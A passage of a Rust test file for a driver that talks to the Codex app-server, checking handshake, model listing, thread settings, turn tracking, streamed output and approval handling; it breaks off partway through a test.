//! The Codex driver line by line: what each line of the app-server becomes,
//! and what each command writes.

use super::*;
use crate::integrated::ReviewTarget;

const M1: &str = "11111111-1111-4111-8111-111111111111";
const M2: &str = "22222222-2222-4222-8222-222222222222";
const THREAD: &str = "thread-1";

/// The key the driver gives the request the server sent under `raw`.
fn key(driver: &AppServer, raw: &str) -> String {
    format!("{}-{raw}", driver.mark)
}

fn launch_with<'a>(
    vars: &'a HashMap<String, String>,
    adjust: impl FnOnce(&mut Launch<'a>),
) -> AppServer {
    let mut launch = Launch {
        policy: None,
        registry: crate::adapter::test_registry(),
        project: Path::new("/work/demo"),
        env: vars,
        session: None,
        token: None,
        resume: false,
        model: None,
        mode: None,
        effort: None,
        config_dir: None,
        tool_server: None,
        orchestrator: false,
        instructions: None,
        start_only: false,
        resume_at: None,
        fork: None,
        reads_only: false,
        home: None,
        start: &crate::adapter::NO_START,
        agent: &crate::integrated::NO_AGENT_SETTINGS,
    };
    adjust(&mut launch);
    AppServer::new(&launch)
}

fn fresh() -> AppServer {
    launch_with(&HashMap::new(), |_| {})
}

fn read(driver: &mut AppServer, line: Value) -> Reading {
    driver.read(&line.to_string())
}

fn events(driver: &mut AppServer, lines: &[Value]) -> Vec<Event> {
    lines
        .iter()
        .flat_map(|line| read(driver, line.clone()).events)
        .collect()
}

fn written(lines: &[String]) -> Vec<Value> {
    lines
        .iter()
        .map(|line| serde_json::from_str(line).unwrap())
        .collect()
}

fn models() -> Value {
    json!({"data": [
        {"id": "gpt-a", "model": "gpt-a", "displayName": "GPT A", "description": "The big one",
         "hidden": false, "isDefault": true, "defaultReasoningEffort": "medium",
         "supportedReasoningEfforts": [
            {"reasoningEffort": "low", "description": "Fast responses with lighter reasoning"},
            {"reasoningEffort": "medium", "description": ""},
            {"reasoningEffort": "high", "description": "Greater reasoning depth for complex problems"}]},
        {"id": "gpt-b", "model": "gpt-b", "displayName": "GPT B", "hidden": false,
         "defaultReasoningEffort": "minimal",
         "supportedReasoningEfforts": [{"reasoningEffort": "minimal", "description": ""}]},
        {"id": "secret", "model": "secret", "hidden": true, "supportedReasoningEfforts": []},
        {"something": "from a later version"}
    ]})
}

fn thread_started() -> Value {
    json!({
        "thread": {"id": THREAD, "cwd": "/work/demo", "preview": "", "turns": [],
                   "historyMode": "paginated", "ephemeral": false},
        "model": "gpt-a",
        "modelProvider": "openai",
        "reasoningEffort": "medium",
        "approvalPolicy": "on-request",
        "approvalsReviewer": "user",
        "sandbox": {"type": "workspaceWrite", "writableRoots": [], "networkAccess": false},
        "cwd": "/work/demo"
    })
}

/// What `config/read` answers: the user's own workspace sandbox settings
/// among the rest.
fn config() -> Value {
    json!({"config": {"model": "gpt-b", "sandbox_mode": null,
        "sandbox_workspace_write": {"writable_roots": ["/work/shared"], "network_access": true,
                                    "exclude_tmpdir_env_var": false, "exclude_slash_tmp": false}},
        "origins": {}})
}

/// Plays the handshake, answering the opening requests in the order given,
/// and hands back what was written and the events.
fn handshake(driver: &mut AppServer, account: Value) -> (Vec<Value>, Vec<Event>) {
    handshake_with(driver, account, thread_started())
}

/// The handshake, with the thread started as given.
fn handshake_with(
    driver: &mut AppServer,
    account: Value,
    started: Value,
) -> (Vec<Value>, Vec<Event>) {
    handshake_configured(driver, account, started, json!({"result": config()}))
}

/// The handshake, with the thread started and `config/read` answered as
/// given: a `result` or an `error`.
fn handshake_configured(
    driver: &mut AppServer,
    account: Value,
    started: Value,
    configured: Value,
) -> (Vec<Value>, Vec<Event>) {
    let opening = written(&driver.opening());
    assert_eq!(opening[0]["method"], "initialize");
    let mut lines = opening.clone();
    let reading = read(
        driver,
        json!({"id": opening[0]["id"], "result": {
            "userAgent": "chord/0.169.0 (Mac OS 27.2.0; arm64) xterm-256color (chord; 0.8.0)",
            "codexHome": "/h/.codex", "platformFamily": "unix", "platformOs": "macos"}}),
    );
    assert!(reading.fatal.is_none());
    let writes = written(&reading.writes);
    lines.extend(writes.clone());
    let id =
        |method: &str| writes.iter().find(|line| line["method"] == method).unwrap()["id"].clone();
    let thread = writes
        .iter()
        .find(|line| {
            line["method"]
                .as_str()
                .is_some_and(|m| m.starts_with("thread/"))
        })
        .unwrap()["id"]
        .clone();
    let mut out = Vec::new();
    // Out of order: the server answers as each is done.
    for answer in [
        json!({"id": thread, "result": started}),
        json!({"id": id("model/list"), "result": models()}),
        json!({"id": id("account/read"), "result": account}),
        {
            let mut answer = configured.clone();
            answer["id"] = id("config/read");
            answer
        },
    ] {
        let reading = read(driver, answer);
        out.extend(reading.events);
        lines.extend(written(&reading.writes));
    }
    (lines, out)
}

fn ready() -> AppServer {
    let mut driver = fresh();
    handshake(
        &mut driver,
        json!({"account": {"type": "chatgpt", "email": null, "planType": "plus"},
               "requiresOpenaiAuth": true}),
    );
    driver
}

fn notification(method: &str, params: Value) -> Value {
    json!({"method": method, "params": params})
}

fn item(method: &str, item: Value) -> Value {
    notification(
        method,
        json!({"threadId": THREAD, "turnId": "turn-1", "item": item}),
    )
}

/// Sends a message, and plays its answer and the turn's start, in the
/// order Codex sends them.
fn turn(driver: &mut AppServer, message: &str) -> Vec<Event> {
    let line: Value = serde_json::from_str(&driver.message(message, "go", &[]).unwrap()).unwrap();
    events(
        driver,
        &[
            json!({"id": line["id"], "result": {"turn": {"id": "turn-1", "status": "inProgress", "items": []}}}),
            notification(
                "turn/started",
                json!({"threadId": THREAD, "turn": {"id": "turn-1", "status": "inProgress", "items": []}}),
            ),
        ],
    )
}

fn completed(status: &str) -> Value {
    notification(
        "turn/completed",
        json!({"threadId": THREAD, "turn": {"id": "turn-1", "status": status, "items": [],
               "durationMs": 547, "error": null}}),
    )
}

#[test]
fn a_setting_as_codex_spells_it_goes_into_the_thread_s_configuration_as_tables() {
    let mut config = Map::new();
    config.insert("model_reasoning_effort".into(), json!("low"));
    for setting in CODEX_NO_SUBAGENTS {
        set(&mut config, setting);
    }
    // One that names a table another setting made goes into it; one whose
    // path runs through a value replaces the value with a table, as Codex
    // does with a setting on its command line.
    set(&mut config, "model_reasoning_effort.x=1");
    set(&mut config, "features.web_search=true");
    // One that does not read is left out.
    set(&mut config, "features.broken=not json");
    set(&mut config, "no value");
    assert_eq!(
        Value::Object(config),
        json!({
            "model_reasoning_effort": {"x": 1},
            "features": {
                "multi_agent": false,
                "multi_agent_v2": {"disable_native_tools": true},
                "web_search": true,
            },
        })
    );
}

#[test]
fn the_handshake_starts_a_thread_with_the_workbench_s_settings() {
    let vars = HashMap::new();
    let server = PathBuf::from("/opt/workbench/chord-remote");
    let mut driver = launch_with(&vars, |launch| {
        launch.model = Some("gpt-b");
        launch.mode = Some("read-only");
        launch.effort = Some("minimal");
        launch.tool_server = Some(Box::leak(server.clone().into_boxed_path()));
        launch.orchestrator = true;
    });
    let (lines, out) = handshake(
        &mut driver,
        json!({"account": null, "requiresOpenaiAuth": false}),
    );
    let methods: Vec<&str> = lines.iter().filter_map(|l| l["method"].as_str()).collect();
    assert_eq!(
        methods,
        [
            "initialize",
            "initialized",
            "account/read",
            "model/list",
            "config/read",
            "thread/start",
            "account/rateLimits/read",
            "skills/list"
        ]
    );
    assert_eq!(lines[0]["params"]["clientInfo"]["name"], "chord");
    assert_eq!(lines[0]["params"]["capabilities"]["experimentalApi"], false);
    assert!(lines[1].get("id").is_none(), "a notification");
    assert_eq!(
        lines[4]["params"],
        json!({"cwd": "/work/demo", "includeLayers": false})
    );
    let start = &lines[5]["params"];
    assert_eq!(start["cwd"], "/work/demo");
    assert_eq!(start["model"], "gpt-b");
    assert_eq!(start["approvalsReviewer"], "user");
    assert_eq!(start["approvalPolicy"], "on-request");
    assert_eq!(start["sandbox"], "read-only");
    assert_eq!(start["config"]["model_reasoning_effort"], "minimal");
    let tool = &start["config"]["mcp_servers"]["chord"];
    assert_eq!(tool["command"], server.to_string_lossy().as_ref());
    assert_eq!(tool["args"], json!(["mcp"]));
    // A call may take as long as the longest wait and a minute more, so
    // Codex's own minute never cuts a wait short.
    assert_eq!(tool["tool_timeout_sec"], 1860);
    // Only the listed tools run without asking, each by its own approval;
    // nothing is said for the whole server, so the rest ask.
    assert!(tool.get("default_tools_approval_mode").is_none(), "{tool}");
    let approved = tool["tools"].as_object().unwrap();
    assert_eq!(approved.len(), crate::mcp::RUN_UNASKED.len());
    for name in crate::mcp::RUN_UNASKED {
        assert_eq!(
            tool["tools"][name],
            json!({"approval_mode": "approve"}),
            "{name}"
        );
    }
    for name in crate::mcp::ASK_AS_POLICY_SAYS {
        assert!(tool["tools"].get(name).is_none(), "{name}");
    }
    assert_eq!(
        tool["env"],
        json!({"CHORD_ROLE": "orchestrator", "CHORD_VIEW": "conversation"})
    );
    assert!(start.get("threadId").is_none());

    // Ready waits for all four answers, and says the thread's id, then
    // Codex's own settings.
    assert_eq!(out.len(), 2, "{out:?}");
    assert!(matches!(out[1], Event::AgentSettings { .. }));
    let Event::Ready {
        session_id,
        model,
        mode,
        effort,
        version,
        models,
        modes,
        efforts,
        commands,
        default_model,
    } = &out[0]
    else {
        panic!("{out:?}");
    };
    assert_eq!(session_id, THREAD);
    // The model the configuration names, and the one the list marks as
    // its default, are told apart.
    assert_eq!(default_model.as_deref(), Some("gpt-b"));
    assert!(models[0].is_default);
    assert!(!models[1].is_default);
    assert_eq!(model.as_deref(), Some("gpt-a"));
    assert_eq!(effort.as_deref(), Some("medium"));
    assert_eq!(mode.as_deref(), Some("auto"));
    assert_eq!(version.as_deref(), Some("0.169.0"));
    let values: Vec<&str> = models.iter().map(|m| m.value.as_str()).collect();
    assert_eq!(values, ["gpt-a", "gpt-b"], "hidden ones left out");
    assert_eq!(models[0].name.as_deref(), Some("GPT A"));
    // Each effort in Codex's words where it has some, in its order.
    assert_eq!(models[0].efforts, ["low", "medium", "high"]);
    assert_eq!(
        models[0].effort_descriptions,
        BTreeMap::from([
            ("low".into(), "Fast responses with lighter reasoning".into()),
            (
                "high".into(),
                "Greater reasoning depth for complex problems".into()
            ),
        ])
    );
    assert!(models[1].effort_descriptions.is_empty());
    assert_eq!(efforts, &["low", "medium", "high"]);
    let modes: Vec<&str> = modes.iter().map(|m| m.value.as_str()).collect();
    assert_eq!(modes, ["read-only", "auto", "auto-review", "full-access"]);
    let names: Vec<&str> = commands.iter().map(|c| c.name.as_str()).collect();
    assert_eq!(names, ["compact", "rename", "review"]);
}

/// Starts a session whose `model/list` answers its first page with a
/// cursor to a second, and answers that one as given. The values of the
/// models the session is ready with, and the page asked for.
fn paged_start(second: impl FnOnce(Value) -> Value) -> (Option<Vec<String>>, Value) {
    let mut driver = fresh();
    let opening = written(&driver.opening());
    let writes = written(
        &read(
            &mut driver,
            json!({"id": opening[0]["id"], "result": {"userAgent": "chord/0.169.0"}}),
        )
        .writes,
    );
    let id = |method: &str| {
        writes
            .iter()
            .find(|line| {
                line["method"]
                    .as_str()
                    .is_some_and(|m| m.starts_with(method))
            })
            .unwrap()["id"]
            .clone()
    };
    let mut first = models();
    first["nextCursor"] = json!("2");
    let mut out = events(
        &mut driver,
        &[
            json!({"id": id("thread/"), "result": thread_started()}),
            json!({"id": id("account/read"), "result": {"account": null, "requiresOpenaiAuth": false}}),
            json!({"id": id("config/read"), "result": config()}),
        ],
    );
    let reading = read(
        &mut driver,
        json!({"id": id("model/list"), "result": first}),
    );
    assert!(reading.events.is_empty(), "not ready before the last page");
    let asked = written(&reading.writes)[0].clone();
    out.extend(read(&mut driver, second(asked["id"].clone())).events);
    let models = out.iter().find_map(|event| match event {
        Event::Ready { models, .. } => Some(models.iter().map(|m| m.value.clone()).collect()),
        _ => None,
    });
    (models, asked)
}

#[test]
fn a_session_reads_every_page_of_the_models_before_it_is_ready() {
    let (models, asked) = paged_start(|id| {
        json!({"id": id, "result": {"data": [
            {"id": "gpt-c", "model": "gpt-c", "displayName": "GPT C", "hidden": false,
             "supportedReasoningEfforts": []},
            {"id": "gpt-a", "model": "gpt-a", "displayName": "GPT A", "hidden": false,
             "supportedReasoningEfforts": []}
        ], "nextCursor": null}})
    });
    assert_eq!(asked["method"], "model/list");
    assert_eq!(asked["params"], json!({"cursor": "2"}));
    assert_eq!(models.unwrap(), ["gpt-a", "gpt-b", "gpt-c"], "each once");
}

#[test]
fn a_page_of_models_that_fails_leaves_the_pages_before_it() {
    let (models, _) = paged_start(
        |id| json!({"id": id, "error": {"code": -32600, "message": "invalid cursor: 2"}}),
    );
    assert_eq!(models.unwrap(), ["gpt-a", "gpt-b"]);
}

#[test]
fn a_thread_that_names_no_effort_runs_at_its_model_s_default() {
    let ready_effort = |model: &str| {
        let mut driver = fresh();
        let mut started = thread_started();
        // As Codex answers when neither the user nor the start sets one.
        started["model"] = json!(model);
        started["reasoningEffort"] = Value::Null;
        let (_, out) = handshake_with(
            &mut driver,
            json!({"account": null, "requiresOpenaiAuth": false}),
            started,
        );
        match &out[0] {
            Event::Ready { effort, .. } => effort.clone(),
            other => panic!("{other:?}"),
        }
    };
    assert_eq!(ready_effort("gpt-a").as_deref(), Some("medium"));
    assert_eq!(ready_effort("gpt-b").as_deref(), Some("minimal"));
    assert_eq!(ready_effort("unlisted"), None, "nothing to go by");

    // An effort the start asked for still wins.
    let vars = HashMap::new();
    let mut driver = launch_with(&vars, |launch| launch.effort = Some("high"));
    let mut started = thread_started();
    started["reasoningEffort"] = Value::Null;
    let (_, out) = handshake_with(
        &mut driver,
        json!({"account": null, "requiresOpenaiAuth": false}),
        started,
    );
    assert!(
        matches!(&out[0], Event::Ready { effort: Some(e), .. } if e == "high"),
        "{out:?}"
    );
}

#[test]
fn a_resume_names_the_thread_and_gives_the_tool_server_the_session() {
    let vars = HashMap::new();
    let server = PathBuf::from("/opt/workbench/chord-remote");
    let mut driver = launch_with(&vars, |launch| {
        launch.session = Some("thread-old");
        launch.token = Some("token-old");
        launch.resume = true;
        launch.tool_server = Some(Box::leak(server.into_boxed_path()));
    });
    let opening = written(&driver.opening());
    let reading = read(
        &mut driver,
        json!({"id": opening[0]["id"], "result": {"userAgent": "chord/0.169.0"}}),
    );
    let resume = written(&reading.writes)
        .into_iter()
        .find(|line| line["method"] == "thread/resume")
        .unwrap();
    assert_eq!(resume["params"]["threadId"], "thread-old");
    assert_eq!(resume["params"]["excludeTurns"], true);
    assert_eq!(resume["params"]["approvalsReviewer"], "user");
    assert_eq!(
        resume["params"]["config"]["mcp_servers"]["chord"]["env"],
        json!({"CHORD_SESSION": "token-old", "CHORD_VIEW": "conversation"})
    );
}

#[test]
fn a_fresh_thread_s_tool_server_is_told_the_session_before_codex_names_it() {
    let vars = HashMap::new();
    let server = PathBuf::from("/opt/workbench/chord-remote");
    let mut driver = launch_with(&vars, |launch| {
        launch.token = Some("token-fresh");
        launch.tool_server = Some(Box::leak(server.into_boxed_path()));
    });
    let opening = written(&driver.opening());
    let reading = read(
        &mut driver,
        json!({"id": opening[0]["id"], "result": {"userAgent": "chord/0.169.0"}}),
    );
    let start = written(&reading.writes)
        .into_iter()
        .find(|line| line["method"] == "thread/start")
        .unwrap();
    assert_eq!(
        start["params"]["config"]["mcp_servers"]["chord"]["env"],
        json!({"CHORD_SESSION": "token-fresh", "CHORD_VIEW": "conversation"})
    );
}

#[test]
fn signed_out_is_told_after_ready_with_the_claude_driver_s_kind() {
    let mut driver = fresh();
    let (lines, out) = handshake(
        &mut driver,
        json!({"account": null, "requiresOpenaiAuth": true}),
    );
    assert!(
        !lines
            .iter()
            .any(|line| line["method"] == "account/rateLimits/read"),
        "no limits to read for an account not signed in"
    );
    assert!(matches!(out[0], Event::Ready { .. }));
    assert!(matches!(out[1], Event::AgentSettings { .. }));
    assert!(
        matches!(&out[2], Event::Error { kind: ErrorKind::NotLoggedIn, message } if message.contains("codex login")),
        "{out:?}"
    );

    // An account that needs no OpenAI login, such as a provider of the
    // user's own, is signed in.
    let mut driver = fresh();
    let (_, out) = handshake(
        &mut driver,
        json!({"account": null, "requiresOpenaiAuth": false}),
    );
    assert!(!out.iter().any(|event| matches!(event, Event::Error { .. })));
}

#[test]
fn an_old_version_or_a_refused_handshake_ends_the_session() {
    let mut driver = fresh();
    let opening = written(&driver.opening());
    let reading = read(
        &mut driver,
        json!({"id": opening[0]["id"], "result": {"userAgent": "chord/0.150.2 (Linux)"}}),
    );
    assert!(reading.writes.is_empty(), "nothing more is asked");
    let (kind, message) = reading.fatal.unwrap();
    assert_eq!(kind, ErrorKind::Protocol);
    assert!(message.contains("0.150.2"), "{message}");

    let mut driver = fresh();
    let opening = written(&driver.opening());
    let reading = read(
        &mut driver,
        json!({"id": opening[0]["id"], "error": {"code": -32600, "message": "Already initialized"}}),
    );
    assert!(reading.fatal.unwrap().1.contains("Already initialized"));

    // A thread that cannot start ends it too.
    let mut driver = fresh();
    let opening = written(&driver.opening());
    let writes = written(
        &read(
            &mut driver,
            json!({"id": opening[0]["id"], "result": {"userAgent": "chord/0.169.0"}}),
        )
        .writes,
    );
    let thread = writes
        .iter()
        .find(|l| l["method"] == "thread/start")
        .unwrap();
    let reading = read(
        &mut driver,
        json!({"id": thread["id"], "error": {"code": -32600, "message": "no such model"}}),
    );
    let (kind, message) = reading.fatal.unwrap();
    assert_eq!(kind, ErrorKind::Agent);
    assert!(message.contains("no such model"), "{message}");

    // A version it cannot read is spoken to.
    assert_eq!(numbers("0.169.0-alpha.2"), Some((0, 169, 0)));
    assert_eq!(version_of("garbage"), None);
}

#[test]
fn a_message_is_a_turn_named_by_the_message_whichever_comes_first() {
    let mut driver = ready();
    let line: Value = serde_json::from_str(&driver.message(M1, "hello", &[]).unwrap()).unwrap();
    assert_eq!(line["method"], "turn/start");
    assert_eq!(line["params"]["threadId"], THREAD);
    assert_eq!(line["params"]["clientUserMessageId"], M1);
    assert_eq!(line["params"]["input"][0]["text"], "hello");
    assert!(
        line["params"].get("model").is_none(),
        "nothing settled to carry"
    );

    // The answer first, then the notification.
    let out = events(
        &mut driver,
        &[
            json!({"id": line["id"], "result": {"turn": {"id": "turn-1", "status": "inProgress"}}}),
            notification(
                "turn/started",
                json!({"threadId": THREAD, "turn": {"id": "turn-1"}}),
            ),
        ],
    );
    assert_eq!(
        out,
        [Event::TurnStarted {
            messages: vec![M1.into()]
        }]
    );
    events(&mut driver, &[completed("completed")]);

    // The notification first, then the answer: the turn names nothing
    // until the answer says it is the message's, and then names it again,
    // which the core takes as the message taken into the running turn.
    let line: Value = serde_json::from_str(&driver.message(M2, "go", &[]).unwrap()).unwrap();
    let out = events(
        &mut driver,
        &[
            notification(
                "turn/started",
                json!({"threadId": THREAD, "turn": {"id": "turn-2"}}),
            ),
            json!({"id": line["id"], "result": {"turn": {"id": "turn-2"}}}),
        ],
    );
    assert_eq!(
        out,
        [
            Event::TurnStarted { messages: vec![] },
            Event::TurnStarted {
                messages: vec![M2.into()]
            }
        ]
    );

    // A turn the agent began itself names nothing.
    events(&mut driver, &[completed("completed")]);
    let out = events(
        &mut driver,
        &[notification(
            "turn/started",
            json!({"threadId": THREAD, "turn": {"id": "turn-3"}}),
        )],
    );
    assert_eq!(out, [Event::TurnStarted { messages: vec![] }]);
}

#[test]
fn an_answer_that_comes_after_its_turn_has_ended_names_the_message_taken() {
    let mut driver = ready();
    let line: Value = serde_json::from_str(&driver.message(M1, "go", &[]).unwrap()).unwrap();
    let out = events(
        &mut driver,
        &[
            notification(
                "turn/started",
                json!({"threadId": THREAD, "turn": {"id": "turn-1"}}),
            ),
            completed("failed"),
            json!({"id": line["id"], "result": {"turn": {"id": "turn-1"}}}),
        ],
    );
    assert!(
        matches!(out.as_slice(), [
            Event::TurnStarted { messages },
            Event::TurnEnded { .. },
            last,
        ] if messages.is_empty() && *last == Event::message(M1, MessageState::Taken, None)),
        "no turn is begun again: {out:?}"
    );
}

#[test]
fn a_message_s_turn_is_the_one_its_answer_names_not_the_next_to_start() {
    let mut driver = ready();
    let line: Value = serde_json::from_str(&driver.message(M1, "go", &[]).unwrap()).unwrap();
    let compaction = |status: &str| {
        notification(
            &format!("turn/{status}"),
            json!({"threadId": THREAD, "turn": {"id": "turn-c", "status": "completed"}}),
        )
    };
    // A compaction turn starts just as the message goes; its answer names
    // another turn, which starts once the compaction is over.
    let out = events(
        &mut driver,
        &[
            compaction("started"),
            json!({"id": line["id"], "result": {"turn": {"id": "turn-m"}}}),
            compaction("completed"),
            notification(
                "turn/started",
                json!({"threadId": THREAD, "turn": {"id": "turn-m"}}),
            ),
        ],
    );
    let started: Vec<&Event> = out
        .iter()
        .filter(|e| matches!(e, Event::TurnStarted { .. }))
        .collect();
    assert_eq!(
        started,
        [
            &Event::TurnStarted { messages: vec![] },
            &Event::TurnStarted {
                messages: vec![M1.into()]
            }
        ],
        "{out:?}"
    );
}

#[test]
fn a_message_the_agent_refuses_is_dropped() {
    let mut driver = ready();
    let line: Value = serde_json::from_str(&driver.message(M1, "hello", &[]).unwrap()).unwrap();
    let out = events(
        &mut driver,
        &[json!({"id": line["id"], "error": {"code": -32600, "message": "thread is busy"}})],
    );
    assert_eq!(
        out,
        [Event::message(
            M1,
            MessageState::Dropped,
            Some("thread is busy".into())
        )]
    );
}

#[test]
fn images_go_as_data_urls_beside_the_text() {
    let mut driver = ready();
    let image = Image {
        media_type: "image/png".into(),
        data: "aGk=".into(),
        at: None,
        picture: None,
    };
    let line: Value = serde_json::from_str(&driver.message(M1, "look", &[image]).unwrap()).unwrap();
    assert_eq!(
        line["params"]["input"][1],
        json!({"type": "image", "url": "data:image/png;base64,aGk="})
    );
    let pdf = Image {
        media_type: "application/pdf".into(),
        data: "x".into(),
        at: None,
        picture: None,
    };
    assert!(driver.message(M2, "", &[pdf]).is_err());
}

#[test]
fn text_and_reasoning_stream_by_block_and_end_whole() {
    let mut driver = ready();
    turn(&mut driver, M1);
    let out = events(
        &mut driver,
        &[
            item(
                "item/started",
                json!({"type": "reasoning", "id": "rs_1", "summary": []}),
            ),
            notification(
                "item/reasoning/summaryPartAdded",
                json!({"itemId": "rs_1", "summaryIndex": 0}),
            ),
            notification(
                "item/reasoning/summaryTextDelta",
                json!({"itemId": "rs_1", "summaryIndex": 0, "delta": "Thinking "}),
            ),
            notification(
                "item/reasoning/summaryTextDelta",
                json!({"itemId": "rs_1", "summaryIndex": 0, "delta": "hard."}),
            ),
            item(
                "item/completed",
                json!({"type": "reasoning", "id": "rs_1", "summary": ["Thinking hard."], "content": []}),
            ),
            item(
                "item/started",
                json!({"type": "agentMessage", "id": "msg_1", "text": ""}),
            ),
            notification(
                "item/agentMessage/delta",
                json!({"itemId": "msg_1", "delta": "po"}),
            ),
            notification(
                "item/agentMessage/delta",
                json!({"itemId": "msg_1", "delta": "ng"}),
            ),
            item(
                "item/completed",
                json!({"type": "agentMessage", "id": "msg_1", "text": "pong", "phase": "final"}),
            ),
        ],
    );
    let thinking = |text: &str, done| Event::Thinking {
        block: "rs_1:0".into(),
        parent: None,
        text: text.into(),
        done,
    };
    let said = |text: &str, done| Event::Text {
        complete_reply: done,
        may_offer_command: done,
        block: "msg_1".into(),
        parent: None,
        text: text.into(),
        done,
    };
    assert_eq!(
        out,
        [
            thinking("Thinking ", false),
            thinking("hard.", false),
            thinking("Thinking hard.", true),
            said("po", false),
            said("ng", false),
            said("pong", true),
        ]
    );
}

#[test]
fn a_command_streams_its_output_and_finishes_with_its_result() {
    let mut driver = ready();
    turn(&mut driver, M1);
    let command = json!({"type": "commandExecution", "id": "call_1",
        "command": "/bin/zsh -lc 'ls -la'", "cwd": "/work/demo",
        "commandActions": [{"type": "listFiles", "command": "ls -la"}],
        "status": "inProgress", "source": "agent"});
    let mut done = command.clone();
    done["status"] = json!("completed");
    done["aggregatedOutput"] = json!("total 0\n");
    done["exitCode"] = json!(0);
    let mut failed = command.clone();
    failed["id"] = json!("call_2");
    failed["status"] = json!("failed");
    failed["exitCode"] = json!(2);
    failed["aggregatedOutput"] = json!("no such file\n");
    let out = events(
        &mut driver,
        &[
            item("item/started", command),
            notification(
                "item/commandExecution/outputDelta",
                json!({"itemId": "call_1", "delta": "total"}),
            ),
            notification(
                "item/commandExecution/outputDelta",
                json!({"itemId": "nobody", "delta": "x"}),
            ),
            item("item/completed", done),
            item("item/completed", failed),
        ],
    );
    assert_eq!(
        out[0],
        Event::ToolStarted {
            call: "call_1".into(),
            parent: None,
            name: "commandExecution".into(),
            kind: ToolKind::Command,
        }
    );
    let Event::ToolInput {
        input: Some(input), ..
    } = &out[1]
    else {
        panic!("{out:?}");
    };
    assert_eq!(input["command"], "/bin/zsh -lc 'ls -la'");
    assert_eq!(
        out[2],
        Event::ToolOutput {
            call: "call_1".into(),
            parent: None,
            delta: "total".into()
        }
    );
    assert!(
        matches!(&out[3], Event::ToolFinished { call, output, error: false, .. }
        if call == "call_1" && output == "total 0\n")
    );
    // A command never seen to start is started when it completes.
    assert!(matches!(&out[4], Event::ToolStarted { call, .. } if call == "call_2"));
    assert!(
        matches!(&out[6], Event::ToolFinished { call, output, error: true, .. }
        if call == "call_2" && output == "no such file\n")
    );
    assert_eq!(out.len(), 7);
}

/// A turn stopped while a command ran.
fn stopped() -> AppServer {
    let mut driver = ready();
    turn(&mut driver, M1);
    events(
        &mut driver,
        &[
            item("item/started", late_command("inProgress")),
            completed("interrupted"),
        ],
    );
    driver
}

fn late_command(status: &str) -> Value {
    json!({"type": "commandExecution", "id": "exec-1", "command": "swift test",
        "cwd": "/work/demo", "commandActions": [], "source": "agent", "status": status,
        "aggregatedOutput": "ok\n", "exitCode": 0})
}

#[test]
fn what_comes_late_of_a_turn_that_is_over_opens_none() {
    let late = |method: &str, params: Value| {
        let mut params = params;
        params["threadId"] = json!(THREAD);
        params["turnId"] = json!("turn-1");
        notification(method, params)
    };
    let mut unknown = late_command("completed");
    unknown["id"] = json!("exec-2");
    let lines = [
        item("item/started", unknown.clone()),
        item("item/completed", unknown),
        item(
            "item/completed",
            json!({"type": "agentMessage", "id": "msg", "text": "Hi"}),
        ),
        item(
            "item/completed",
            json!({"type": "reasoning", "id": "rs", "summary": ["Hm"], "content": []}),
        ),
        item(
            "item/completed",
            json!({"type": "plan", "id": "plan", "text": "1."}),
        ),
        item(
            "item/started",
            json!({"type": "contextCompaction", "id": "compact"}),
        ),
        item(
            "item/completed",
            json!({"type": "contextCompaction", "id": "compact"}),
        ),
        spawn(
            "item/completed",
            "spawn-1",
            json!({"child-1": {"status": "running"}}),
        ),
        late(
            "item/agentMessage/delta",
            json!({"itemId": "msg", "delta": "Hi"}),
        ),
        late(
            "item/reasoning/summaryTextDelta",
            json!({"itemId": "rs", "delta": "Hm", "summaryIndex": 0}),
        ),
        late(
            "item/reasoning/textDelta",
            json!({"itemId": "rs", "delta": "Hm", "contentIndex": 0}),
        ),
        late(
            "item/commandExecution/outputDelta",
            json!({"itemId": "exec-1", "delta": "ok"}),
        ),
        late(
            "turn/plan/updated",
            json!({"plan": [{"step": "a", "status": "pending"}]}),
        ),
        late("turn/diff/updated", json!({"diff": "--- a"})),
        completed("interrupted"),
    ];
    for line in &lines {
        let mut driver = stopped();
        let out = read(&mut driver, line.clone());
        assert_eq!(out.events, [], "{line}");
        assert!(out.writes.is_empty(), "{line}");
        // Nor do they touch a turn that runs by then.
        events(&mut driver, &[turn_started("turn-2")]);
        assert_eq!(read(&mut driver, line.clone()).events, [], "{line}");
        assert!(driver.steer(M2, "more", &[]).is_ok(), "{line}");
    }
}

#[test]
fn a_late_result_finishes_the_step_its_turn_left_open_once() {
    let mut driver = stopped();
    let late = item("item/completed", late_command("completed"));
    assert_eq!(
        events(&mut driver, &[late.clone(), late]),
        [Event::ToolFinished {
            call: "exec-1".into(),
            parent: None,
            output: "ok\n".into(),
            error: false,
            truncated: false,
            changes: vec![],
        }]
    );
}

#[test]
fn a_request_of_a_turn_that_is_over_is_refused_and_not_asked() {
    for (method, result) in [
        (
            "item/commandExecution/requestApproval",
            json!({"decision": "decline"}),
        ),
        (
            "item/fileChange/requestApproval",
            json!({"decision": "decline"}),
        ),
        ("item/tool/requestUserInput", json!({"answers": {}})),
        (
            "mcpServer/elicitation/request",
            json!({"action": "decline", "content": null}),
        ),
    ] {
        let mut driver = stopped();
        let params = json!({"threadId": THREAD, "turnId": "turn-1", "itemId": "exec-1"});
        let out = read(&mut driver, server_request(7, method, params));
        assert_eq!(out.events, [], "{method}");
        assert_eq!(
            written(&out.writes),
            [json!({"id": 7, "result": result})],
            "{method}"
        );
    }
}

#[test]
fn the_driver_is_at_rest_only_while_no_turn_runs_or_is_on_its_way() {
    let mut driver = ready();
    assert!(driver.at_rest(), "idle");
    let line: Value = serde_json::from_str(&driver.message(M1, "go", &[]).unwrap()).unwrap();
    assert!(!driver.at_rest(), "the message is not answered yet");
    // An answer that names no turn leaves the message to the next that
    // starts.
    read(&mut driver, json!({"id": line["id"], "result": {}}));
    assert!(driver.awaited.is_some());
    assert!(!driver.at_rest(), "answered, and not started yet");
    read(&mut driver, turn_started("turn-1"));
    assert!(!driver.at_rest(), "the turn runs");
    read(&mut driver, completed("interrupted"));
    assert!(driver.at_rest(), "the turn is over");

    // A message answered while a turn of Codex's own runs waits for its
    // turn past the end of that one.
    read(&mut driver, turn_started("turn-2"));
    let line: Value = serde_json::from_str(&driver.message(M2, "go", &[]).unwrap()).unwrap();
    read(
        &mut driver,
        json!({"id": line["id"], "result": {"turn": {"id": "turn-3"}}}),
    );
    read(
        &mut driver,
        turn_note("turn/completed", "turn-2", "completed"),
    );
    assert!(!driver.at_rest(), "the message's turn is on its way");
    read(&mut driver, turn_started("turn-3"));
    read(
        &mut driver,
        turn_note("turn/completed", "turn-3", "completed"),
    );
    assert!(driver.at_rest(), "both turns are over");
}

#[test]
fn a_turn_held_at_its_end_is_not_at_rest_until_it_is_told_over() {
    let (home, folder) = crate::run::tests::started(
        "codex-held-rest",
